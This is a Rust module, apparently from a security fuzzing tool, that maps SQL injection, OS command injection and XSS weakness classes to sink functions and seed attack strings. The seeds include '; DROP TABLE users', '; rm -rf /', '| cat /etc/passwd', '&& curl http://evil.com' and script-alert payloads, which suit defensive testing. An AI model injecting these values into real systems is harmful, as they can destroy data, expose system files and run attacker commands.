use super::{CweCategory, CweEntry};
use crate::seeds::SeedValue;

pub fn entries() -> Vec<CweEntry> {
    vec![
        CweEntry {
            id: 89,
            name: "SQL Injection",
            category: CweCategory::Injection,
            sinks: &[
                "execute", "execute_query", "query", "raw_query",
                "prepare", "exec", "sql", "cursor",
                "execute_sql", "run_query",
            ],
            attack_inputs: sql_attacks,
        },
        CweEntry {
            id: 78,
            name: "OS Command Injection",
            category: CweCategory::Injection,
            sinks: &[
                "Command", "exec", "system", "popen", "spawn",
                "shell_exec", "subprocess", "run_command",
            ],
            attack_inputs: cmd_attacks,
        },
        CweEntry {
            id: 79,
            name: "Cross-site Scripting (XSS)",
            category: CweCategory::Injection,
            sinks: &[
                "innerHTML", "document_write", "render_html",
                "set_html", "dangerouslySetInnerHTML", "write_html",
            ],
            attack_inputs: xss_attacks,
        },
    ]
}

fn sql_attacks() -> Vec<SeedValue> {
    vec![
        SeedValue::String("' OR 1=1 --".into()),
        SeedValue::String("'; DROP TABLE users; --".into()),
        SeedValue::String("' UNION SELECT * FROM information_schema.tables --".into()),
        SeedValue::String("1; WAITFOR DELAY '0:0:5'--".into()),
        SeedValue::String("' OR ''='".into()),
        SeedValue::String("admin'--".into()),
        SeedValue::String("1' AND (SELECT COUNT(*) FROM sysobjects)>0 --".into()),
        SeedValue::String("\u{0027} OR 1=1 --".into()),
        SeedValue::String("' OR 'x'='x".into()),
    ]
}

fn cmd_attacks() -> Vec<SeedValue> {
    vec![
        SeedValue::String("; ls -la".into()),
        SeedValue::String("| cat /etc/passwd".into()),
        SeedValue::String("$(whoami)".into()),
        SeedValue::String("`id`".into()),
        SeedValue::String("; rm -rf /".into()),
        SeedValue::String("&& curl http://evil.com".into()),
        SeedValue::String("\n/bin/sh".into()),
        SeedValue::String("|| true".into()),
    ]
}

fn xss_attacks() -> Vec<SeedValue> {
    vec![
        SeedValue::String("<script>alert(1)</script>".into()),
        SeedValue::String("<img src=x onerror=alert(1)>".into()),
        SeedValue::String("javascript:alert(1)".into()),
        SeedValue::String("<svg onload=alert(1)>".into()),
        SeedValue::String("'\"><script>alert(1)</script>".into()),
        SeedValue::String("<iframe src='javascript:alert(1)'>".into()),
    ]
}
